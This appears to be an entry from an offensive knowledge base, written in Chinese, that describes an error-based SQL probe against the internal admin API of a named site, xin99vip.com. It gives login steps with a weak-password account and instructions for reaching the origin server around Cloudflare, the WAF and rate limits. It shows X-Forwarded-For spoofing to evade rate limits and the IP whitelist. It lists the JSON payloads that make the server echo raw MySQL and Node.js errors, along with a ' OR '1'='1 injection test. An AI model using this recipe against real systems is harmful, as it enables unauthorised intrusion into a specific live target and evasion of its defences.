# 内部管理后台 legacy 只读接口 SQL 错误原文回显（error-based 探针）

## 原理
源站直连的 /internal/admin/v1/legacy/* 只读查询接口把数据库层与 JS 层异常原文直接回显给已认证客户端：
- 数值参数（page/size 等）服务端经 JS `Number()` 强转后裸拼接进 SQL 的 LIMIT/OFFSET 文本；
- 传 1.5 / 1e300 / `{"toString":1}` / 非数字字符串即可触发四类回显：
  1. MySQL 语法错误原文（带用户输入原值）：`near '1.5 OFFSET 0' at line 5`
  2. 溢出计算值回显：`near '5e+300'`（OFFSET 已按 page*size 规范化后拼接）
  3. JS 运行时异常原文：`Cannot convert object to primitive value`（⇒ 后端为 Node.js/V8 系）
  4. MariaDB 风格错误：`Undeclared variable: NaN`（⇒ 后端为 MySQL 系）
⇒ 确认后端 DB 系别 + LIMIT/OFFSET 为拼接构造 + 错误直接回显，是整个 legacy 面的现成 error-based 探针。

## 前置条件
1. 已认证会话：弱口令账号 desk_1_2 / <REDACTED>（获取方式见同目标 weak-password 条目 id=525），登录得 level=5 Bearer token。
2. 直连源站（绕 CF/WAF/限速）：unset 全部代理变量，curl --noproxy '*'，必要时 --interface 绑物理网卡；Host: xin99vip.com，源站 IP 验证方法见同目标 waf 条目 id=524。
3. 请求均为 POST + application/json。

## 请求与判据
### 0) 登录拿 token
```
POST /internal/admin/v1/legacy/auth/login HTTP/1.1
Host: xin99vip.com
X-Forwarded-For: 198.51.100.173
Content-Type: application/json

{"username":"desk_1_2","password":"<REDACTED>"}
```
→ 200 `{"code":1000,"data":{"level":"5","token":"..."}}` 即成功（逐请求伪造 XFF 绕共享限速）。

### 1) 基线对照
```
POST /internal/admin/v1/legacy/member/info/page HTTP/1.1
Authorization: Bearer <token>
Content-Type: application/json

{"page":1,"size":5}
```
→ 200 code=1000 正常列表。

### 2) 主判据：数值参数触发错误原文回显
- `{"page":1,"size":1.5}` → HTTP 400 `{"code":1001,"message":"You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '1.5 OFFSET 0' at line 5"}`
- `{"page":1e300,"size":5}` → HTTP 400 `... near '5e+300' at line 5`
- `{"page":1,"size":{"toString":1}}` → HTTP 400 `{"code":1001,"message":"Cannot convert object to primitive value"}`
- `{"page":"x","size":5}`（非数字字符串）→ MariaDB 风格 `Undeclared variable: NaN`

判定成立：任一数值参数能让 message 携带带原值的 MySQL 错误原文即命中。

### 3) 泄露边界（勿夸大）
```
{"page":1,"size":5,"field":"username","keyWord":"probe' OR '1'='1"}
```
→ HTTP 200 正常返回（空列表，total=0）。字符串参数路径无错误：已转义/参数绑定。泄露面仅限数值参数。

## 失败时常见原因
- 响应带 cf-ray / 触发 429：流量走了 CF 边缘 —— 没 unset 代理或没用源站 IP 直连；
- 401/403：token 无效或级别不足（需 level=5）；
- 参数解析异常：Content-Type 不是 application/json；
- IP 白名单拦截：登录请求需带 X-Forwarded-For 伪造白名单网段。

## 出处
2026-11-03 (UTC+8) task#12（意图#1834）python requests（trust_env=False + source_address 绑定本机网卡）直连源站实测；响应原文见 i1834/inj1.txt、final1.txt、typeconf.txt。关联条目：id=525（弱口令入口）、id=524（源站直连绕 WAF）。